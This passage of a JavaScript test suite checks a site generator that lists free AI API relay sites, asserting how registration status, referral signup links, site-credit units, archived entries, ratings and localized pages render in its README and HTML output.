  const r = signupRoute(FIXED_SNAP);
  assert.deepEqual([r.state, r.short, r.note], ['unknown', null, null]);
  assert.equal(acceptsNew(FIXED_SNAP), true, '拿不到字段不等于停注');
  assert.equal(acceptsNew(SHUT_SNAP), false);
});
test('停注的站点不算进「全注册能拿多少」，否则是虚报', () => {
  const shutLive = { generatedAt: iso(0), sites: [{ ...SHUT_SNAP, id: 'demo' }] };
  const openLive = { generatedAt: iso(0), sites: [{ ...OPEN_SNAP, id: 'demo' }] };
  const shutHtml = renderHtml({ meta: META, sites: [SITE], live: shutLive, css: '', groups: [], history: HIST });
  const openHtml = renderHtml({ meta: META, sites: [SITE], live: openLive, css: '', groups: [], history: HIST });
  assert.match(openHtml, /首日最高 <b>\$120<\/b>/);
  assert.doesNotMatch(shutHtml, /首日最高/, '唯一的站停注了，就不该再有「首日最高」这个数');
  assert.match(shutHtml, /可注册 <b>0\/1<\/b>/);
  // 卡片留在页面上（老用户还用得着），但额度划掉、主按钮降级
  assert.match(shutHtml, /class="card[^"]*shut"/);
  assert.match(shutHtml, /<b class="struck">\$120<\/b>/);
  assert.doesNotMatch(shutHtml, /免费注册 Demo 站/);
});
test('停注的站不参与「最耐用」排序，README 里额度划掉、状态写停注', () => {
  const shutLive = { generatedAt: iso(0), sites: [{ ...SHUT_SNAP, id: 'demo' }] };
  const cmp = renderComparePage({ meta: META, sites: [SITE], live: shutLive, css: '' });
  assert.doesNotMatch(cmp, /最耐用 <b>/, '唯一候选停注了就没有「最划算」的答案');
  assert.match(cmp, /<tr class="shut">/);
  const md = renderReadme({ meta: META, sites: [SITE], live: shutLive, groups: [], history: HIST });
  assert.match(md, /🟡 停注/);
  assert.match(md, /<del>\$120<\/del>/);
  assert.match(md, /已停注 · 仍可打开/);
  assert.doesNotMatch(md, /全注册一遍/, '没有还收人的站时不该给合计');
});
test('有需要手填邀请码的站才在总表显示「邀请码」，并保留手填提示', () => {
  const live = { generatedAt: iso(0), sites: [{ id: 'demo', online: true, registerOpen: true }] };
  const plain = renderReadme({ meta: META, sites: [SITE], live, groups: [], history: HIST });
  assert.doesNotMatch(overviewTables(plain)[0], /邀请码/, '没有站需要手填时不该多出邀请码提示');

  const coded = { ...SITE, inviteCode: 'zMRe' };
  const md = renderReadme({ meta: META, sites: [coded], live, groups: [], history: HIST });
  const codedTable = overviewTables(md)[0];
  assertValidOverviewTable(codedTable, '手填邀请码表');
  assert.match(codedTable, /注册 · 邀请码/, '最后一列标题应合并注册与邀请码');
  assert.match(codedTable, /邀请码：<code>zMRe<\/code>/);
  assert.match(md, /注册表单里有一栏要\*\*自己填\*\*/);

  // 注册链接没带邀请参数的站（邀请码要进群领）不能写「注册链接中已自带」
  const bare = { ...SITE, id: 'bare', name: 'Bare', signupUrl: 'https://bare.test' };
  const mixed = renderReadme({ meta: META, sites: [coded, bare], live, groups: [], history: HIST });
  const bareBlock = findSiteBlock(mixed, 'Bare');
  assert.ok(bareBlock.includes('邀请码：—') && !bareBlock.includes('注册链接中已自带'));

  // 邀请码写在路径里（Mirasim 的 /r/<码>）也是链接自带，不能因为没有查询串就写成「—」
  const pathRef = { ...SITE, id: 'pathref', name: 'PathRef', signupUrl: 'https://pathref.test/r/a-abc123' };
  const pathMd = renderReadme({ meta: META, sites: [coded, bare, pathRef], live, groups: [], history: HIST });
  assert.ok(findSiteBlock(pathMd, 'PathRef').includes('注册链接中已自带'));
  assert.ok(findSiteBlock(pathMd, 'Bare').includes('邀请码：—'));
});
test('投稿公告在首屏：排在总表和大标题之前，给模板选择页、论坛收录说明和 Issue 区入口，不设论坛硬门槛', () => {
  const live = { generatedAt: iso(0), sites: [{ id: 'demo', online: true, registerOpen: true }] };
  const FORUM = { ...META, forumUrl: 'https://forum.test/' };
  const choose = `${META.repoUrl}/issues/new/choose`;
  const md = renderReadme({ meta: FORUM, sites: [SITE], live, groups: [], history: HIST });
  const tip = md.indexOf('> [!TIP]');
  assert.ok(tip > 0 && tip < md.indexOf('## 🚀 一分钟上车'), '公告要在首屏，排在总表之前');
  const top = md.slice(tip, md.indexOf('## 🚀 一分钟上车'));
  assert.ok(top.includes(`(${choose})`) && top.includes('(https://forum.test/t/listing)') && top.includes(`[逛逛 Issue 区](${META.repoUrl}/issues)`));
  const bottom = md.slice(md.indexOf('## 🤝 收录新的福利站'), md.indexOf('## ⚠️ 免责声明'));
  for (const part of [top, bottom]) {
    assert.match(part, /个人邀请/, '顶部公告和底部步骤都要明确支持个人带邀请链接/邀请码推荐');
    assert.match(part, /非强制|不作为提交门槛/, '论坛发帖与实测反馈应为推荐而非强制门槛');
    assert.doesNotMatch(part, /3 位|只贴个人邀请码的不收/, '旧的 3 人实测硬门槛和禁个人邀请码文案不能残留');
  }
  assert.match(bottom, /不能花钱插队/);
  assert.doesNotMatch(md, /我来收录/, '底部不能再承诺「投了就收录」，和顶部口径打架');
  assert.match(md, /Issue 区和论坛里的投稿由网友自行发布，未经本仓库核实/);

  const html = renderHtml({ meta: FORUM, sites: [SITE], live, css: '', groups: [], history: HIST });
  const hero = html.slice(html.indexOf('<header class="hero">'), html.indexOf('</header>'));
  assert.ok(hero.includes('<p class="announce">'), '首页 hero 里要有投稿公告');
  assert.ok(hero.indexOf('class="announce"') < hero.indexOf('<h1>'), '公告排在大标题上方');
  for (const url of [choose, 'https://forum.test/t/listing', `${META.repoUrl}/issues`]) assert.ok(hero.includes(`href="${url}"`), url);
  assert.match(hero, /个人邀请码/);
  assert.doesNotMatch(hero, /3 位/);

  // 没有配置论坛的仓库照样能用，不留下指向空地址的链接
  const plain = renderReadme({ meta: META, sites: [SITE], live, groups: [], history: HIST });
  assert.ok(plain.includes(`(${choose})`) && !plain.includes('undefined') && !plain.includes('t/listing'));
});
test('用户评分：只收能核对的数字，论坛打不开时沿用上一次', () => {
  const state = { sites: [
    { id: 'demo', stars: 4.46, ratings: 12 }, { id: 'none', stars: null, ratings: 0 }, { id: 'high', stars: 9, ratings: 3 },
    { id: 'half', stars: 4, ratings: 1.5 }, { id: 7, stars: 4, ratings: 2 }, null,
  ] };
  assert.deepEqual(pickRatings(state, null, 'T'), { at: 'T', sites: { demo: { stars: 4.5, count: 12 } } });
  const old = { at: 'S', sites: { demo: { stars: 3, count: 4 } } };
  for (const bad of [null, undefined, {}, { sites: 'x' }]) assert.equal(pickRatings(bad, old), old);
  assert.equal(pickRatings(null), null);
  const meta = { forumUrl: 'https://forum.test/' };
  assert.deepEqual(reviewOf(meta, { ratings: old }, 'demo'), { url: 'https://forum.test/t/site-demo', stars: 3, count: 4 });
  assert.deepEqual(reviewOf(meta, {}, 'demo'), { url: 'https://forum.test/t/site-demo', stars: null, count: 0 });
  assert.equal(reviewOf(meta, { ratings: old }, 'constructor').count, 0);
  assert.equal(reviewOf({}, { ratings: old }, 'demo'), null);
});
test('用户评分出现在主表、卡片和详情页，没人打分时请人来写第一条', () => {
  const FORUM = { ...META, forumUrl: 'https://forum.test/' };
  const live = (ratings) => ({ generatedAt: iso(0), sites: [{ id: SITE.id, online: true, registerOpen: true }], ...(ratings ? { ratings } : {}) });
  const rated = live({ at: iso(0), sites: { [SITE.id]: { stars: 4.5, count: 12 } } });
  const url = `https://forum.test/t/site-${SITE.id}`;
  const readme = (l, meta = FORUM) => renderReadme({ meta, sites: [SITE], live: l, groups: [], history: HIST });
  assert.ok(readme(rated).includes(`<a href="${url}">⭐ 4.5（12 人）</a>`));
  assert.ok(readme(live()).includes(`<a href="${url}">来写第一条</a>`));
  assert.ok(!readme(rated, META).includes('用户评分'), '没有论坛就没有用户评分');
  for (const md of [readme(rated), readme(live()), readme(live(), META)]) {
    assertValidOverviewTable(overviewTables(md)[0], '用户评分总表');
  }
  const page = (l) => renderHtml({ meta: FORUM, sites: [SITE], live: l, css: '', groups: [], history: HIST });
  assert.ok(page(rated).includes(`<a href="${url}">⭐ <b>4.5</b>（12 人）</a>`));
  assert.ok(page(live()).includes('还没有评分，来写第一条'));
});
test('停注变动进日志时带上接口口径，别让人以为是我们猜的', () => {
  const [ev] = D({ ...snap(), registerOpen: true }, { ...snap(), registerOpen: false });
  assert.equal(ev.type, 'register_closed');
  assert.match(ev.text, /register_enabled=false/);
  assert.match(ev.text, /老用户不受影响/);
  assert.equal(ev.severity, 'major', '停注必须能触发 Release / 推送');
});

console.log('历史区与非数值权益：归档不能继续推荐，新站不虚报额度');
const ARCHIVED = {
  ...SITE, id: 'retired', name: '已停用示例', recommended: false,
  signupUrl: 'https://retired.test/register?aff=old',
  archived: { at: '2026-09-21', reason: '用户反馈不可用 <不可当 HTML>' },
  credits: { signup: 9000 },
};
const ARCHIVED_LIVE = {
  ...LIVE,
  sites: [...LIVE.sites, { ...FIXED_SNAP, id: ARCHIVED.id, models: [{ name: 'retired-only-model', fixedPrice: 0.1 }] }],
};
test('归档分组不改变源数组；活跃顺序保留，历史按日期倒序', () => {
  const later = { ...ARCHIVED, id: 'later', archived: { at: '2026-09-23' } };
  const input = [ARCHIVED, SITE, later];
  assert.deepEqual(activeSites(input).map((s) => s.id), ['demo']);
  assert.deepEqual(archivedSites(input).map((s) => s.id), ['later', 'retired']);
  assert.deepEqual(input.map((s) => s.id), ['retired', 'demo', 'later']);
  assert.equal(isArchived({ archived: false }), false);
  assert.equal(archivedAt(SITE), null);
  assert.equal(archivedReason(later), '站点已不可用');
  assert.deepEqual(activeSites(), []);
  assert.deepEqual(archivedSites(), []);
});
test('首页只在历史区展示归档站，不留卡片、注册入口、模型和额度', () => {
  const html = renderHtml({ meta: META, sites: [SITE, ARCHIVED], live: ARCHIVED_LIVE, css: '', groups: [], history: HIST });
  const main = html.slice(html.indexOf('<body>'), html.indexOf('<section id="graveyard">'));
  assert.ok(!main.includes(ARCHIVED.name));
  assert.ok(!html.includes(ARCHIVED.signupUrl));
  assert.ok(!html.includes('retired-only-model'));
  assert.ok(!html.includes('$9000'));
  assert.match(html, /历史区 · 已停用站点/);
  assert.match(html, /用户反馈不可用 &lt;不可当 HTML&gt;/);
  const items = jsonLd(html).flat().find((x) => x['@type'] === 'ItemList').itemListElement;
  assert.deepEqual(items.map((x) => x.name), [SITE.name]);
});
test('README 归档站只留历史条目，不进总表与美元合计', () => {
  const md = renderReadme({ meta: META, sites: [SITE, ARCHIVED], live: ARCHIVED_LIVE, groups: [], history: HIST });
  const main = md.slice(0, md.indexOf('## 📦 历史区'));
  assert.ok(!main.includes(ARCHIVED.name));
  assert.ok(!md.includes(ARCHIVED.signupUrl));
  assert.ok(!md.includes('$9000'));
  assert.match(md, /\*\*\$120\*\*/);
  assert.ok(md.includes(`[变动日志](${META.pagesUrl}changelog/)`));
});
test('横评与当前可用性也过滤归档站；旧快照不能把它加回来', () => {
  assert.equal(estimateTurns(ARCHIVED, FIXED_SNAP), null);
  for (const render of [renderComparePage, renderStatusPage]) {
    const html = render({ meta: META, sites: [SITE, ARCHIVED], live: ARCHIVED_LIVE, css: '', history: HIST });
    assert.ok(!html.includes(ARCHIVED.name));
    assert.ok(!html.includes('sites/retired/'));
  }
});
test('旧详情页改成 noindex 归档说明，不留过期注册和配置', () => {
  const html = renderSitePage({ meta: META, site: ARCHIVED, snap: FIXED_SNAP, live: ARCHIVED_LIVE, css: '', history: HIST });
  assert.match(html, /name="robots" content="noindex,follow"/);
  assert.match(html, /已归档/);
  assert.match(html, /href="\.\.\/\.\.\/#graveyard"/);
  assert.ok(!html.includes(ARCHIVED.signupUrl));
  assert.ok(!html.includes('ANTHROPIC_BASE_URL'));
  assert.ok(!html.includes('$9000'));
});
test('归档事件写清移入历史区，而不是把保留的记录说成已删除', () => {
  const [event] = diffSnapshots({ sites: [{ id: ARCHIVED.id }] }, { generatedAt: iso(0), sites: [] }, [ARCHIVED]);
  assert.equal(event.type, 'site_removed');
  assert.match(event.text, /移入历史区 已停用示例：用户反馈不可用/);
});
test('所有站点都归档时，首页和 README 仍可正常生成', () => {
  const args = { meta: META, sites: [ARCHIVED], live: ARCHIVED_LIVE, css: '', groups: [], history: HIST };
  assert.match(renderHtml(args), /历史区 · 已停用站点/);
  assert.match(renderReadme(args), /历史区 · 已停用站点/);
});
test('变动日志保留历史事件，但只给未归档站提供推荐详情入口', () => {
  const html = renderChangelogPage({ meta: META, groups: GROUPS, live: LIVE, css: '', siteIds: ['agentrouter'] });
  assert.match(html, /新收录 GoRouter/);
  assert.match(html, /sites\/agentrouter\//);
  assert.ok(!html.includes('href="../sites/gorouter/"'));
});
const CATALOG = JSON.parse(await readFile(new URL('../data/sites.json', import.meta.url), 'utf8')).sites;
const JARVIS = CATALOG.find((s) => s.id === 'jarvis');
test('贾维斯排在在架站点第 6 位，使用指定邀请链接并按 Responses 协议登记', () => {
  assert.equal(JARVIS.signupUrl, 'https://jarvisai.to/register?aff=EAP5TEKHSWUR');
  assert.equal(JARVIS.homeUrl, 'https://jarvisai.to');
  assert.equal(JARVIS.panel, 'sub2api');
  assert.equal(JARVIS.statusApi, 'https://jarvisai.to/api/v1/settings/public');
  assert.equal(signupProbeUrl(JARVIS), JARVIS.signupUrl);
  assert.deepEqual(JARVIS.endpoints, { anthropic: null, openai: 'https://jarvisai.to/v1' });
  assert.equal(JARVIS.openaiWireApi, 'responses');
  assert.equal(JARVIS.openaiAuthRequired, true);
  assert.equal(JARVIS.defaultModel, 'gpt-6.1-sol');
  const plan = creditPlan(JARVIS);
  assert.equal(plan.signup, null);
  assert.equal(plan.invite, null);
  assert.equal(plan.daily, 300);
  assert.equal(plan.approx, true);
  assert.equal(firstDayLabel(plan), '≈$300');
  assert.equal(breakdown(plan), '首签 ≈$300');
  assert.equal(perDay(plan), '≈$300/天');
  assert.deepEqual(usdTotals([plan]), { count: 1, best: 300, total: 300, resetting: false, others: [] });
  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[17]), '贾维斯');
  assert.ok(rows[17].includes('<b>≈$300</b>') && rows[17].includes('≈$300/天'));
  assert.ok(rows[17].includes('<a href="https://jarvisai.to/register?aff=EAP5TEKHSWUR"><b>点此注册 →</b></a>'));
  assert.ok(rows[17].includes('OpenAI') && !rows[17].includes('Anthropic'));
  const args = { meta: META, sites: [JARVIS], live: { sites: [] }, css: '', groups: [], history: HIST };
  const jarvisMd = renderReadme(args);
  const site = renderSitePage({ ...args, site: JARVIS });
  assert.ok(jarvisMd.includes('wire_api = "responses"'));
  assert.ok(jarvisMd.includes('requires_openai_auth = true'));
  const curlTargets = [...jarvisMd.matchAll(/curl -s "?([^"\s]+)"?/g)].map(([, url]) => new URL(url));
  const expectedResponsePath = new URL(JARVIS.endpoints.openai).pathname.concat('/responses');
  assert.ok(curlTargets.some((url) =>
    url.origin === new URL(JARVIS.endpoints.openai).origin && url.pathname === expectedResponsePath,
  ));
  assert.ok(!jarvisMd.includes('client.chat.completions.create'));
  assert.ok(site.includes('wire_api = &quot;responses&quot;'));
  assert.ok(site.includes('requires_openai_auth = true'));
  assert.ok(site.includes('OpenAI Responses'));
  assert.ok(!site.includes('client.chat.completions.create'));
  assert.match(site, /<title>贾维斯 注册入口 \/ 邀请码 \/ 免费额度 \/ Codex 配置/);
  assert.match(site, /name="description" content="贾维斯：Codex 专用公益站/);
  assert.ok(site.includes('gpt-6.1-sol'));
  assert.ok(site.includes('Issue #174'));
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：贾维斯保留指定邀请链接、约 $300 签到口径与 Responses 说明`, () => {
    const args = { meta: META, sites: [JARVIS], site: JARVIS, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.jarvis;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes('≈$300'));
      assert.ok(output.includes(JARVIS.signupUrl));
    }
    assert.ok(copy.registration.includes('aff=EAP5TEKHSWUR'));
    assert.ok(copy.notes.includes('Responses'));
  });
}
const WANJIA = CATALOG.find((s) => s.id === 'wanjiadenghuo');
test('万家灯火的站内订阅与人民币体验额度分开展示，付费签到不计入免费额度', () => {
  const plan = creditPlan(WANJIA);
  assert.equal(plan.firstDay, 50);
  assert.equal(plan.daily, null);
  assert.equal(firstDayLabel(plan), '50 站内刀 + ¥2 通用体验额度');
  assert.match(perDay(plan), /充值 ¥10.*¥0.1～1/);
  const totals = usdTotals([creditPlan(AR), plan]);
  assert.equal(totals.total, 175);
  assert.equal(totals.count, 1);
  assert.match(othersNote(totals.others), /50 站内刀 \+ ¥2 通用体验额度.*进群绑定 QQ/);
});
test('万家灯火总表、首页、详情和横评均显示进群绑定福利及充值签到门槛', () => {
  const args = { meta: META, sites: [WANJIA], live: { sites: [] }, css: '', groups: [] };
  const readme = renderReadme(args);
  const row = findSiteBlock(readme, '万家灯火');
  assert.match(row, /进群绑定 QQ 后领取 50 站内刀 \+ ¥2 通用体验额度/);
  assert.match(row, /充值 ¥10 后可签到/);
  assert.match(row, /1064350952.*GPT「不降智」/);
  assert.ok(!readme.includes('注册即送'));
  for (const html of [renderHtml(args), renderSitePage({ ...args, site: WANJIA })]) {
    assert.match(html, /50 站内刀 \+ ¥2 通用体验额度/);
    assert.match(html, /进群绑定 QQ 后领取/);
    assert.match(html, /充值 ¥10 后可签到/);
  }
  assert.match(renderComparePage(args), /50 站内刀 \+ ¥2 通用体验额度/);
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：万家灯火体验额度、领取条件和签到门槛在总表与详情保持一致`, () => {
    const args = { meta: META, sites: [WANJIA], site: WANJIA, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.wanjiadenghuo;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes(`¥2 ${copy.signupExtraLabel}`));
      assert.ok(output.includes(copy.signupLabel));
      assert.ok(output.includes(copy.dailyNote));
    }
  });
}
const REDAPI = CATALOG.find((s) => s.id === 'redapi');
// Redapi（Issue #85）与万家灯火同属 sub2api + QQ 群绑定领订阅：站内余额以 $ 计价，
// 但运营方声明赠送余额不代表等值美元，返利按 1 返利额度 = ¥1 直接转入余额，所以登记为站内刀。
test('Redapi 进群绑定 QQ 领 50 站内刀订阅 + 0.5 站内刀通用余额，站内刀不计入美元合计', () => {
  assert.equal(REDAPI.signupUrl, 'https://redapi.vip/register?aff=KCKPKZ2GTFAU');
  assert.equal(REDAPI.panel, 'sub2api');
  assert.equal(REDAPI.statusApi, 'https://redapi.vip/api/v1/settings/public');
  assert.equal(signupProbeUrl(REDAPI), REDAPI.signupUrl);
  assert.deepEqual(REDAPI.endpoints, { anthropic: 'https://redapi.vip', openai: 'https://redapi.vip/v1' });
  const plan = creditPlan(REDAPI);
  assert.equal(plan.unit, 'site-usd');
  assert.equal(plan.firstDay, 50);
  assert.equal(plan.invite, null, '邀请链接只给邀请人返利，被邀请人没有额外赠额');
  assert.equal(plan.daily, null, '群内签到数额未公示，不编数字');
  assert.equal(firstDayLabel(plan), '50 站内刀 + 0.5 站内刀 通用余额');
  assert.equal(breakdown(plan), '进群绑定 QQ 后领取 50 站内刀 + 0.5 站内刀 通用余额');
  assert.match(perDay(plan), /QQ 群内可 \/签到/);
  const totals = usdTotals([creditPlan(AR), plan]);
  assert.equal(totals.total, 175);
  assert.equal(totals.count, 1);
  assert.match(othersNote(totals.others), /50 站内刀 \+ 0\.5 站内刀 通用余额.*进群绑定 QQ/);
  const all = activeSites(CATALOG);
  const withRedapi = usdTotals(all.map((s) => creditPlan(s)));
  const withoutRedapi = usdTotals(all.filter((s) => s.id !== 'redapi').map((s) => creditPlan(s)));
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  assert.deepEqual(usdOnly(withRedapi), usdOnly(withoutRedapi), '美元合计、站数和首日最高都不因 Redapi 变化');
  assert.ok(withRedapi.others.some((o) => o.name === 'Redapi'), 'Redapi 进「非美元站」单独说明');
  const [event] = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [{ id: REDAPI.id }] }, [REDAPI]);
  assert.match(event.text, /^新收录 Redapi：.*50 站内刀/);
  assert.ok(!event.text.includes('$'), '站内刀不能写成美元');
});
test('Redapi 在总表第二行，首页、详情和横评都显示进群绑定领取、链接自带邀请码与站内刀口径', () => {
  const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const rows = overviewBlocks(md);
  assert.equal(blockSiteName(rows[3]), 'Redapi');
  const row = rows[3];
  assert.ok(row.includes('进群绑定 QQ 后领取 50 站内刀 + 0.5 站内刀 通用余额'));
  assert.ok(row.includes('<a href="https://redapi.vip/register?aff=KCKPKZ2GTFAU"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'), 'aff 参数在链接里，不用手填邀请码');
  assert.ok(row.includes('894796942'));
  assert.ok(!row.includes('$50') && !row.includes('注册即送'));
  const args = { meta: META, sites: [REDAPI], live: LIVE, css: '', groups: [], history: HIST };
  const site = renderSitePage({ ...args, site: REDAPI });
  for (const html of [renderHtml(args), site]) {
    assert.ok(html.includes('50 站内刀 + 0.5 站内刀 通用余额'));
    assert.ok(html.includes('进群绑定 QQ 后领取'));
    assert.ok(html.includes('QQ 群内可 /签到'));
  }
  assert.ok(site.includes('https://redapi.vip/v1'));
  assert.ok(site.includes('不代表等值美元'));
  const faq = jsonLd(site).flat().find((x) => x['@type'] === 'FAQPage');
  assert.equal(faq.mainEntity.length, REDAPI.faq.length);
  assert.ok(renderComparePage(args).includes('50 站内刀 + 0.5 站内刀 通用余额'));
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：Redapi 的站内单位、领取条件和群内签到在总表、首页与详情保持一致`, () => {
    const args = { meta: META, sites: [REDAPI], site: REDAPI, live: { sites: [] }, css: '', catalog };
    const copy = catalog.sites.redapi;
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes(`0.5 ${catalog.ui.siteUnits} ${copy.signupExtraLabel}`));
      assert.ok(output.includes(copy.signupLabel));
      assert.ok(output.includes(copy.dailyNote));
      assert.ok(!output.includes('$50'));
    }
  });
}
const MIRASIM = CATALOG.find((s) => s.id === 'mirasim');
// Mirasim 的 Go $1/月套餐已从官网下线（2026-12-03 核对），真实目录不再登记订阅。
// 订阅区块和「只有免费范围、没有美元赠额」的渲染，改用 2026-09-23 核对时的 Go 快照作样例。
const GO_SAMPLE = {
  ...MIRASIM,
  signupUrl: 'https://mirasim.ai/r/go-kx9cd5',
  remarks: undefined,
  credits: { signup: null, invite: null, dailyCheckin: null, approx: false, note: '自带 Key 免费；赠额未公示' },
  subscription: {
    name: 'Go',
    monthlyUsd: 1,
    windowHours: 5,
    estimates: [
      { model: 'Kimi K3', requests: 130 },
      { model: 'GLM 5.3 Flash', requests: 1900 },
      { model: 'DS 4.1 Flash', requests: 7800 },
    ],
    sourceUrl: 'https://mirasim.ai/pricing',
    verifiedAt: '2026-09-23',
  },
  faq: [
    ['通过本页链接注册就送一个月 Go 吗？', '公开定价页没有这样的承诺。已公开的赠月活动是邀请者邀请 3 位好友，且三人都开通 Go 后，邀请者获得 1 个月 Go；被邀请人的权益以账号页为准。'],
  ],
};
test('在架站点按目录排序，无限可能 API 排第一、OpenDesign Router 第二、LLMlux 中转第五、Pirten 开发者计划 公益第一、12ZX 公益第二，Claude Agent 排末位，Penguin Go 与 Muse 等归档站点进入历史区', () => {
  assert.deepEqual(activeSites(CATALOG).map((site) => site.id), ['wuxiankeneng', 'opendesign-router', 'docode', 'redapi', 'llmlux', 'pirten', '12zx', 'chatflowsai', 'omniai', 'xingchi', 'jarvis', 'keyruo', 'openminds', 'agentrouter', 'mirasim', 'anyrouter', 'happycode', 'primerelay', 'codex-relay', 'matrix', 'wanjiadenghuo', 'claudeagent']);
  for (const id of ['conduit', 'omnirush', 'artbloom', 'gorouter', 'tabitoken', 'rawchat', 'cheapcodex', 'flushapi', 'justdowork', 'kktoken', 'nofx', 'penguin', 'muse']) assert.equal(isArchived(CATALOG.find((s) => s.id === id)), true);
  assert.equal(new Set(CATALOG.map((s) => s.id)).size, CATALOG.length);
  assert.equal(MIRASIM.signupUrl, 'https://mirasim.ai/r/a-yajgc4p8');
  const OMNIAI = CATALOG.find((s) => s.id === 'omniai');
  assert.equal(OMNIAI.signupUrl, 'https://sub.omniai.cc/register?aff=CWPJYJMPCYJ8');
  assert.equal(OMNIAI.homeUrl, 'https://sub.omniai.cc');
  assert.equal(OMNIAI.statusApi, 'https://sub.omniai.cc/api/v1/settings/public');
  const XINGCHI = CATALOG.find((s) => s.id === 'xingchi');
  assert.equal(XINGCHI.signupUrl, 'https://xingchiapi.com/register?aff=CXARLY8QZFFR');
  assert.equal(XINGCHI.homeUrl, 'https://xingchiapi.com');
  assert.equal(XINGCHI.statusApi, 'https://xingchiapi.com/api/v1/settings/public');
  assert.equal(XINGCHI.panel, 'sub2api');
});
const XINGCHI = CATALOG.find((s) => s.id === 'xingchi');
test('星驰管家换用 xingchiapi.com 站内邀请链接（aff=CXARLY8QZFFR）并使用 sub2api 公开配置探测', async () => {
  assert.equal(signupProbeUrl(XINGCHI), XINGCHI.signupUrl);
  assert.ok(!JSON.stringify(XINGCHI).includes('inv_8111640723'), '旧的 Telegram 机器人邀请参数要全部换掉');
  assert.ok(!JSON.stringify(XINGCHI).includes('xingchi66bot'), '不再指向旧 Telegram 机器人入口');
  const plan = creditPlan(XINGCHI);
  assert.equal(plan.unit, 'usd');
  assert.equal(plan.signup, 1000);
  const snap = await probeSite(XINGCHI, async (url) => {
    assert.equal(url, 'https://xingchiapi.com/api/v1/settings/public');
    return {
      ok: true,
      ms: 95,
      json: {
        code: 0,
        message: 'success',
        data: {
          site_name: '星驰API公益站',
          version: '0.2.33',
          registration_enabled: true,
          payment_enabled: false,
          linuxdo_oauth_enabled: true,
        },
      },
    };
  });
  assert.equal(snap.apiOk, true);
  assert.equal(snap.systemName, '星驰API公益站');
  assert.equal(snap.version, '0.2.33');
  assert.equal(snap.registerOpen, true);
  assert.equal(snap.topupEnabled, false);
  assert.deepEqual(snap.loginMethods, ['LinuxDO', '账号密码']);
  const all = activeSites(CATALOG);
  const live = { generatedAt: iso(0), sites: all.map((s) => ({ id: s.id, online: true, registerOpen: true })) };
  const md = renderReadme({ meta: META, sites: CATALOG, live, groups: [], history: HIST });
  const row = findSiteBlock(md, '星驰管家');
  assert.ok(row, '总表里应有星驰管家');
  assert.ok(row.includes('<a href="https://xingchiapi.com/register?aff=CXARLY8QZFFR"><b>点此注册 →</b></a>'));
  assert.ok(row.includes('注册链接中已自带'));
  assert.ok(row.includes('aff=CXARLY8QZFFR'));
  assert.ok(!md.includes('inv_8111640723') && !md.includes('xingchi66bot'));
  const args = { meta: META, sites: [XINGCHI], live: LIVE, css: '', groups: [], history: HIST };
  for (const html of [renderHtml(args), renderSitePage({ ...args, site: XINGCHI })]) {
    assert.ok(html.includes('https://xingchiapi.com/register?aff=CXARLY8QZFFR'));
    assert.ok(!html.includes('inv_8111640723') && !html.includes('xingchi66bot'));
  }
});
for (const locale of TRANSLATED_LANGUAGES) {
  const catalog = JSON.parse(await readFile(new URL(`../data/locales/${locale.id}.json`, import.meta.url), 'utf8'));
  test(`${locale.id}：星驰管家同步切换为 xingchiapi.com 邀请链接（aff=CXARLY8QZFFR），不再保留旧机器人参数`, () => {
    const copy = catalog.sites.xingchi;
    const args = { meta: META, sites: [XINGCHI], site: XINGCHI, live: { sites: [] }, css: '', catalog };
    assert.ok(!JSON.stringify(copy).includes('inv_8111640723'));
    assert.ok(!JSON.stringify(copy).includes('xingchi66bot'));
    assert.ok(copy.registration.includes('aff=CXARLY8QZFFR'));
    assert.ok(copy.remarks.includes('aff=CXARLY8QZFFR'));
    for (const output of [renderLocalizedReadme(args), renderLocalizedHome(args), renderLocalizedSite(args)]) {
      assert.ok(output.includes('https://xingchiapi.com/register?aff=CXARLY8QZFFR'));
      assert.ok(!output.includes('inv_8111640723') && !output.includes('xingchi66bot'));
    }
  });
}
const OMNIAI = CATALOG.find((s) => s.id === 'omniai');
// 2026-12-06 OmniAI 改用站内「邀请好友」页的推广链接：aff 只锁定推荐人，注册邀请码仍要去 Telegram 机器人领。
// 被邀请人首次有效调用得 $800、累计有效消费 $500 后再得 $1000，都是站内 API 余额（站点不开放充值），
// 所以 800 按站内刀登记成邀请额度、不进美元合计；1000 有消费门槛，只写进文案。
test('OmniAI 换用站内推广链接：邀请额度 800 站内刀不计入美元合计，注册邀请码仍去 Telegram 机器人领', () => {
  assert.equal(signupProbeUrl(OMNIAI), OMNIAI.signupUrl);
  assert.ok(!JSON.stringify(OMNIAI).includes('ref_8111640723'), '旧的 Telegram 机器人推广参数要全部换掉');
  const plan = creditPlan(OMNIAI);
  assert.equal(plan.unit, 'site-usd');
  assert.equal(plan.signup, null);
  assert.equal(plan.invite, 800);
  assert.equal(plan.daily, null, '签到奖励未公示，不编数字');
  assert.equal(firstDayLabel(plan), '800 站内刀');
  assert.equal(breakdown(plan), '本页邀请 800 站内刀');
  const all = activeSites(CATALOG);
  const usdOnly = ({ count, best, total }) => ({ count, best, total });
  const withOmni = usdTotals(all.map((s) => creditPlan(s)));
